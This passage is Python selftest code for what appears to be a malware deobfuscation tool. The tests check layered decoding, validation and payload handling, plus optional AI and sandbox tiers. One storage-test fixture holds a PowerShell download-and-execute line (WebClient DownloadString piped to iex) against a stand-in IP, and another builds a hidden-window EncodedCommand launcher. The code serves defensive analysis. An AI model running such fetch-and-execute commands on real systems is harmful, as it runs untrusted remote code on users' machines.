        if fmt not in ("html", "md", "json"):
            print("--out must end in .html, .md or .json", file=sys.stderr)
            return 2
        exporter = service("export_report")
        blob = exporter(report, fmt) if exporter else json.dumps(report, indent=2,
                                                                  default=str).encode()
        atomic_write(out.resolve(), blob)
        print(f"\nReport written to {out}")
    return 0 if ctx.status == "done" else 1


command("analyze", "analyze a file locally and print the verdict",
        lambda p: (p.add_argument("file"),
                   p.add_argument("--no-ai", action="store_true", help="local-only analysis (default)"),
                   p.add_argument("--ai", metavar="PROVIDER", help="enable AI with this provider"),
                   p.add_argument("--out", help="write report.(html|md|json)"),
                   p.add_argument("--password", help="zip / Office password"),
                   p.add_argument("--max-depth", type=int, default=None),
                   p.add_argument("--sandbox", action="store_true",
                                  help="allow the Docker sandbox tier (if available)"),
                   p.add_argument("--quiet", action="store_true")))(_pl_cmd_analyze)


# --- selftests -----------------------------------------------------------------

@contextlib.contextmanager
def _pl_isolated(engines: Iterable[_Entry] = (), services: dict[str, Any] | None = None,
                 keep_extractors: bool = False) -> Iterator[None]:
    """Temporarily replace the registry plug-ins (tests must not see other parts)."""
    saved = {k: list(getattr(REG, k)) for k in ("engines", "extractors", "ingest_hooks",
                                                "post_hooks")}
    saved_b = dict(REG.beautifiers)
    saved_s = dict(REG.services)
    try:
        REG.engines[:] = list(engines)
        if not keep_extractors:
            REG.extractors[:] = []
        REG.ingest_hooks[:] = []
        REG.post_hooks[:] = []
        REG.beautifiers.clear()
        for k in ("ai_polish_justification", "beautify", "sandbox_available", "payload_hashes"):
            REG.services.pop(k, None)
        for k, v in (services or {}).items():
            if v is None:
                REG.services.pop(k, None)
            else:
                REG.services[k] = v
        yield
    finally:
        for k, v in saved.items():
            getattr(REG, k)[:] = v
        REG.beautifiers.clear()
        REG.beautifiers.update(saved_b)
        REG.services.clear()
        REG.services.update(saved_s)


def _pl_fake_b64(calls: list | None = None) -> _Entry:
    def fn(ctx: AnalysisContext, layer: Layer) -> list[Child] | None:
        if calls is not None:
            calls.append(layer.id)
        m = re.fullmatch(r"\s*B64:([A-Za-z0-9+/=]+)\s*", layer.text)
        if not m:
            return None
        return [Child(base64.b64decode(m.group(1)), "Base64 decode", "fake-b64-engine")]
    return _Entry("fake-b64-engine", fn, 10, ("*",), "python")


def _pl_wrap_b64(text: str, n: int) -> bytes:
    data = text.encode()
    for _ in range(n):
        data = b"B64:" + base64.b64encode(data)
    return data


@selftest("pipeline: layer loop decodes nested layers", "pipeline")
def _st_pl_loop() -> None:
    events: list[dict] = []
    with _pl_isolated([_pl_fake_b64()]):
        ctx = run_analysis(_pl_wrap_b64('Write-Host "hello"', 3), "loop.txt", AnalysisOptions(),
                           events.append, save=False)
    try:
        assert ctx.status == "done", ctx.error
        assert len(ctx.layers) == 4, [lyr.to_dict(False) for lyr in ctx.layers]
        assert [lyr.status for lyr in ctx.layers] == ["decoded"] * 3 + ["final"]
        assert ctx.layers[3].lang == "powershell" and ctx.layers[3].depth == 3
        assert 'Write-Host "hello"' in ctx.final_script["text"]
        assert ctx.final_script["layer_id"] == 3
        types = {e["type"] for e in events}
        assert {"stage", "layer", "done"} <= types, types
        assert any(e["type"] == "layer" and e["id"] == 3 for e in events)
        assert any(a["engine"] == "fake-b64-engine" for a in ctx.audit)
    finally:
        ctx.cleanup()


@selftest("pipeline: depth limit stops the loop", "pipeline")
def _st_pl_depth() -> None:
    def grow(ctx: AnalysisContext, layer: Layer) -> list[Child]:
        # every round reveals one more (new) indicator, so each output is a real change
        return [Child(f"echo http://h{layer.id}.example.test/".encode(), "Next stage", "fake-grow")]
    with _pl_isolated([_Entry("fake-grow", grow, 1, ("*",), "python")]):
        ctx = run_analysis(b"echo hello", "d.txt", AnalysisOptions(max_depth=3), save=False)
    ctx.cleanup()
    assert len(ctx.layers) == 4, len(ctx.layers)
    assert ctx.layers[-1].status == "skipped" and ctx.layers[-1].depth == 3
    assert any("maximum depth" in n for n in ctx.layers[-1].notes)


@selftest("pipeline: validation rejects garbage, unknown_obfuscation", "pipeline")
def _st_pl_validation() -> None:
    rnd = random.Random(7).randbytes(4096)
    parent = Layer(0, None, b"iex ([char]87+[char]114+[char]105+[char]116+[char]101+[char]45+[char]72)")
    ok, why = validate_child(parent, Child(rnd, "x", "fake"))
    assert not ok, why
    ok, _ = validate_child(parent, Child(parent.data, "x", "fake"))
    assert not ok
    ok, _ = validate_child(parent, Child(parent.data.upper() + b"  \r\n", "x", "fake"))
    assert not ok                                  # whitespace/case only change
    ok, why = validate_child(parent, Child(b'Write-Host "hello"', "x", "fake"))
    assert ok, why
    ok, _ = validate_child(parent, Child(parent.data + b"\r\n" + parent.data.lower(), "x", "f"))
    assert not ok                                  # only repeated lines (line endings/case)
    ok, why = validate_child(parent, Child(b"Write-Host 1", "x", "f"), ancestors={sha256_hex(b"Write-Host 1")})
    assert not ok and "cycle" in why, why
    calls: list[int] = []

    def garbage(ctx: AnalysisContext, layer: Layer) -> list[Child]:
        calls.append(layer.id)
        return [Child(rnd, "Bogus", "fake-garbage")]
    blob = base64.b64encode(random.Random(1).randbytes(3000)).decode()
    sample = f"$p = '{blob}'\n$d = [Convert]::FromBase64String($p)\n".encode()
    with _pl_isolated([_Entry("fake-garbage", garbage, 1, ("*",), "python")]):
        ctx = run_analysis(sample, "obf.ps1", AnalysisOptions(), save=False)
    ctx.cleanup()
    assert calls == [0] and len(ctx.layers) == 1
    assert ctx.layers[0].status == "unknown_obfuscation", ctx.layers[0].status
    with _pl_isolated([]):
        ctx = run_analysis(sample, "obf.ps1", AnalysisOptions(), save=False)
    ctx.cleanup()
    assert ctx.layers[0].status == "unknown_obfuscation"


@selftest("pipeline: validation requires obfuscation reduction", "pipeline")
def _st_pl_score_gate() -> None:
    assert service("validate_child") is validate_child
    obf = Layer(0, None, ("$s = " + "+".join(f"[char]{ord(c)}" for c in 'Write-Host "hello"')
                          + "; iex $s").encode(), kind="script", lang="powershell")
    ch = Child(b'Write-Host "hello"', "Character-code decoding", "fake")
    ok, why = validate_child(obf, ch)
    assert ok and ch.meta["score_after"] < ch.meta["score_before"], (why, ch.meta)
    plain = Layer(0, None, b'Write-Host "hello"\nWrite-Host "bye"\n', kind="script", lang="powershell")
    ok, why = validate_child(plain, Child(b'Write-Host "hello"\n\nWrite-Host  "bye"; ', "Reformat", "fake"))
    assert not ok, why                                    # reformatting is not decoding
    ok, why = validate_child(plain, Child(b'& { ' + plain.data + b' }', "Wrap", "fake"))
    assert not ok and "re-wraps" in why, why
    ok, why = validate_child(plain, Child(b'Write-Host "hello"\n$u="http://n.example.test/x"', "x", "f"))
    assert ok and "IOC" in why, why
    events: list[dict] = []
    with _pl_isolated([_pl_fake_b64()]):
        ctx = run_analysis(_pl_wrap_b64('Write-Host "hello"', 2), "g.txt", AnalysisOptions(), events.append,
                           save=False)
    ctx.cleanup()
    assert "score_before" in ctx.layers[1].meta and "score_after" in ctx.layers[1].meta


@selftest("pipeline: growing re-emulation does not loop", "pipeline")
def _st_pl_growth() -> None:
    def grow(ctx: AnalysisContext, layer: Layer) -> list[Child]:
        # mimics an emulator that echoes its input plus the spawned sub-command
        return [Child(layer.data.replace(b"\r\n", b"\n") + b"\necho hello", "Batch emulation", "fake-bat")]
    with _pl_isolated([_Entry("fake-bat", grow, 1, ("*",), "python")]):
        ctx = run_analysis(b"@echo off\r\ncmd.exe /c echo hello\r\n", "g.bat", AnalysisOptions(), save=False)
    ctx.cleanup()
    # appending to the input is a re-wrap: at most the first expansion may be kept, never a loop
    assert len(ctx.layers) <= 2, [lyr.to_dict(False) for lyr in ctx.layers]
    assert all(lyr.status in ("final", "decoded") for lyr in ctx.layers)


@selftest("pipeline: duplicate output marks layer decoded, not unknown", "pipeline")
def _st_pl_duplicate() -> None:
    inner = b'Write-Host "hello"'
    blob = base64.b64encode(inner).decode()

    def eng(ctx: AnalysisContext, layer: Layer) -> list[Child] | None:
        m = re.search(r"\$x = '([A-Za-z0-9+/=]+)'", layer.text)
        if m and "Pad" in layer.text:
            return [Child(base64.b64decode(m.group(1)), "Base64 decode", "fake-dup")]
        if layer.id == 0:
            # root decodes to an obfuscated wrapper and (separately) to the inner script
            pad = base64.b64encode(random.Random(4).randbytes(400)).decode()
            return [Child(f"$Pad='{pad}'; $x = '{blob}'".encode(), "Unwrap", "fake-dup"),
                    Child(inner, "Unwrap", "fake-dup")]
        return None
    sample = ("$s='" + base64.b64encode(random.Random(8).randbytes(500)).decode() + "'").encode()
    with _pl_isolated([_Entry("fake-dup", eng, 1, ("*",), "python")]):
        ctx = run_analysis(sample, "dup.ps1", AnalysisOptions(), save=False)
    ctx.cleanup()
    by_text = {lyr.data: lyr for lyr in ctx.layers}
    wrapper = next(lyr for lyr in ctx.layers if lyr.data.startswith(b"$Pad="))
    assert wrapper.status == "decoded", [lyr.to_dict(False) for lyr in ctx.layers]
    assert wrapper.meta.get("duplicate_of") == by_text[inner].id
    assert not [lyr for lyr in ctx.layers if lyr.status == "unknown_obfuscation"]


@selftest("pipeline: re-emulating a captured eval layer ends final, not unknown", "pipeline")
def _st_pl_settled() -> None:
    code = ("var _0x1a2b=['a','b'];" + ";".join(f"_0x1a2b[{i % 2}]+_0x3c4d" for i in range(12))).encode()

    def emu(ctx: AnalysisContext, layer: Layer) -> list[Child] | None:
        if layer.id == 0:
            return [Child(code, "JavaScript eval capture", "fake-emu")]
        # re-emulating the captured code only yields the same eval'd string again
        return [Child(layer.data, "JavaScript eval capture", "fake-emu"),
                Child(layer.data + b"\n", "JavaScript eval capture", "fake-emu")]
    sample = b"eval(atob('" + base64.b64encode(code) + b"'));"
    with _pl_isolated([_Entry("fake-emu", emu, 1, ("*",), "emulation")]):
        ctx = run_analysis(sample, "e.js", AnalysisOptions(), save=False)
    ctx.cleanup()
    assert len(ctx.layers) == 2, [lyr.to_dict(False) for lyr in ctx.layers]
    assert ctx.layers[1].triage.get("obfuscated"), ctx.layers[1].triage
    assert ctx.layers[1].status == "final", ctx.layers[1].status
    assert ctx.layers[0].status == "decoded"


@selftest("pipeline: terminal payload stops the branch", "pipeline")
def _st_pl_payload() -> None:
    mz = bytearray(1024)
    mz[0:2] = b"MZ"
    struct.pack_into("<I", mz, 0x3C, 0x80)
    mz[0x80:0x84] = b"PE\x00\x00"
    calls: list[int] = []

    def drop(ctx: AnalysisContext, layer: Layer) -> list[Child]:
        calls.append(layer.id)
        return [Child(bytes(mz), "Hex decode", "fake-drop", name="stage2.exe")]
    with _pl_isolated([_Entry("fake-drop", drop, 1, ("*",), "python")]):
        ctx = run_analysis(b"$h = '4d5a90'; Write-Host $h", "drop.ps1", AnalysisOptions(), save=False)
    ctx.cleanup()
    assert calls == [0], calls
    assert ctx.layers[1].kind in ("pe", "dotnet") and ctx.layers[1].status == "payload"
    assert sha256_hex(bytes(mz)) in ctx.payloads


@selftest("pipeline: AI tier never runs when AI is off", "pipeline")
def _st_pl_ai_off() -> None:
    ai_calls: list[int] = []
    polish_calls: list[int] = []

    def fake_ai(ctx: AnalysisContext, layer: Layer) -> None:
        ai_calls.append(layer.id)
        return None
    sample = ("$p='" + base64.b64encode(random.Random(2).randbytes(600)).decode() + "'").encode()
    svc = {"ai_polish_justification": lambda ctx: polish_calls.append(1) or None}
    with _pl_isolated([_Entry("fake-ai", fake_ai, 1, ("*",), "ai")], svc):
        ctx = run_analysis(sample, "a.ps1", AnalysisOptions(ai=False, provider="fake"), save=False)
        ctx.cleanup()
        assert ai_calls == [] and polish_calls == [], (ai_calls, polish_calls)
        ctx = run_analysis(sample, "a.ps1", AnalysisOptions.from_dict({"ai": False, "provider": "x"}),
                           save=False)
        ctx.cleanup()
        assert ai_calls == []
        ctx = run_analysis(sample, "a.ps1", AnalysisOptions(ai=True, provider="fake"), save=False)
        ctx.cleanup()
        assert ai_calls == [0] and polish_calls == [1], (ai_calls, polish_calls)


@selftest("pipeline: sandbox tier skipped unless enabled and available", "pipeline")
def _st_pl_sandbox() -> None:
    calls: list[int] = []

    def fake_sb(ctx: AnalysisContext, layer: Layer) -> None:
        calls.append(layer.id)
    eng = [_Entry("fake-sandbox", fake_sb, 1, ("*",), "sandbox")]
    with _pl_isolated(eng, {"sandbox_available": lambda: False}):
        ctx = run_analysis(b"Write-Host 'x'", "s.ps1", AnalysisOptions(sandbox=True), save=False)
        ctx.cleanup()
    assert calls == []
    with _pl_isolated(eng, {"sandbox_available": lambda: True}):
        ctx = run_analysis(b"Write-Host 'x'", "s.ps1", AnalysisOptions(sandbox=False), save=False)
        ctx.cleanup()
        assert calls == []
        ctx = run_analysis(b"Write-Host 'x'", "s.ps1", AnalysisOptions(sandbox=True), save=False)
        ctx.cleanup()
    assert calls == [0]


@selftest("pipeline: tier order, recipe tracking, tokens saved, broken engine", "pipeline")
def _st_pl_tiers() -> None:
    order: list[str] = []

    def mk(name: str, tier: str, out: bytes | None, raise_: bool = False, rid: str | None = None
           ) -> _Entry:
        def fn(ctx: AnalysisContext, layer: Layer) -> list[Child] | None:
            if layer.id:
                return None
            order.append(name)
            if raise_:
                raise RuntimeError("boom")
            if out is None:
                return None
            return [Child(out, "Recipe decode", name, recipe_id=rid, meta={"tokens_saved": 1200})]
        return _Entry(name, fn, 50, ("*",), tier)
    engines = [mk("t-emul", "emulation", b"Write-Host 'late'"),
               mk("t-recipe", "recipe", b'Write-Host "hello"', rid="rcp-test-1"),
               mk("t-binref", "binref", None, raise_=True), mk("t-python", "python", None)]
    sample = ("$p='" + base64.b64encode(random.Random(5).randbytes(300)).decode() + "'").encode()
    with _pl_isolated(engines):
        ctx = run_analysis(sample, "t.ps1", AnalysisOptions(), save=False)
    ctx.cleanup()
    assert order == ["t-binref", "t-python", "t-recipe"], order
    assert ctx.recipes_used and ctx.recipes_used[0]["id"] == "rcp-test-1"
    assert ctx.ai_usage["tokens_saved"] == 1200
    assert ctx.layers[1].recipe_id == "rcp-test-1"
    assert any(a["engine"] == "t-binref" and not a.get("ok", True) for a in ctx.audit)


@selftest("pipeline: storage roundtrip, search, siblings, delete, retention", "pipeline")
def _st_pl_storage() -> None:
    mz = bytearray(600)
    mz[0:2] = b"MZ"

    def drop(ctx: AnalysisContext, layer: Layer) -> list[Child] | None:
        m = re.fullmatch(r"\s*B64:([A-Za-z0-9+/=]+)\s*", layer.text)
        if m:
            return [Child(base64.b64decode(m.group(1)), "Base64 decode", "fake-b64-engine",
                          recipe_id="rcp-sib")]
        if "DROP" in layer.text:
            return [Child(bytes(mz), "Payload carve", "fake-carve", is_payload=True)]
        return None
    inner = (b"$u = 'hxxp://evil-test[.]example.test/a.ps1'\n"
             b"(New-Object Net.WebClient).DownloadString('http://198.51.100.7/x') | iex # DROP")
    sample = b"B64:" + base64.b64encode(inner)
    with _pl_isolated([_Entry("fake", drop, 1, ("*",), "recipe")]):
        ctx = run_analysis(sample, "store me.ps1", AnalysisOptions(family_label="TestFam"))
        ctx2 = run_analysis(sample + b" ", "sibling.ps1", AnalysisOptions())
    aid = ctx.id
    rep = call("store_get", aid)
    assert rep and rep["id"] == aid and rep["sample"]["sha256"] == ctx.sha256
    assert call("store_sample", aid) == sample
    assert call("store_layer", aid, 0) == sample
    assert call("store_layer", aid, 1) == inner
    assert call("store_layer", aid, 99) is None
    psha = sha256_hex(bytes(mz))
    assert call("store_payload", psha) == bytes(mz)
    zips = list((data_dir() / "samples").glob("*.zip"))
    assert zips and all(not z.read_bytes().count(sample[:20]) for z in zips)   # wrapped at rest
    ids = [r["id"] for r in call("store_list")]
    assert aid in ids and ctx2.id in ids
    for q in (ctx.sha256, ctx.md5, ctx.sha1, sha256_hex(inner), md5_hex(bytes(mz)),
              "evil-test.example.test", "hxxp://evil-test[.]example[.]test/a.ps1", "198.51.100.7",
              "Base64 decode", "TestFam"):
        hits = [r["id"] for r in call("store_search", q)]
        assert aid in hits, (q, hits)
    assert ctx2.id in [r["id"] for r in call("store_siblings", aid)]
    st = call("store_stats")
    assert st["analyses"] >= 2
    assert any(a == aid for a, _ in call("store_all_samples"))
    assert call("store_delete", aid) is True
    assert call("store_get", aid) is None and call("store_sample", aid) is None
    assert call("store_delete", aid) is False
    assert call("store_payload", psha) == bytes(mz)          # still used by ctx2
    con = _st_conn()
    con.execute("UPDATE an_analyses SET created_ts=? WHERE id=?", (time.time() - 40 * 86400, ctx2.id))
    assert call("store_cleanup", 30) == 1
    assert call("store_get", ctx2.id) is None and call("store_payload", psha) is None


@selftest("pipeline: end-to-end EncodedCommand reaches Write-Host", "pipeline")
def _st_pl_e2e_encoded() -> None:
    assert service("ps_simplify") is not None, "ps_simplify service missing (build with part 40)"
    enc = base64.b64encode('Write-Host "hello"'.encode("utf-16-le")).decode()
    sample = f"powershell.exe -NoProfile -WindowStyle Hidden -EncodedCommand {enc}".encode()
    ctx = run_analysis(sample, "enc.ps1", AnalysisOptions(), save=False)
    ctx.cleanup()
    text = ctx.final_script.get("text", "")
    assert 'Write-Host "hello"' in text or "write-host \"hello\"" in text.lower(), \
        (text[:300], [lyr.to_dict(False) for lyr in ctx.layers])
    assert ctx.final_script.get("layer_id", 0) > 0
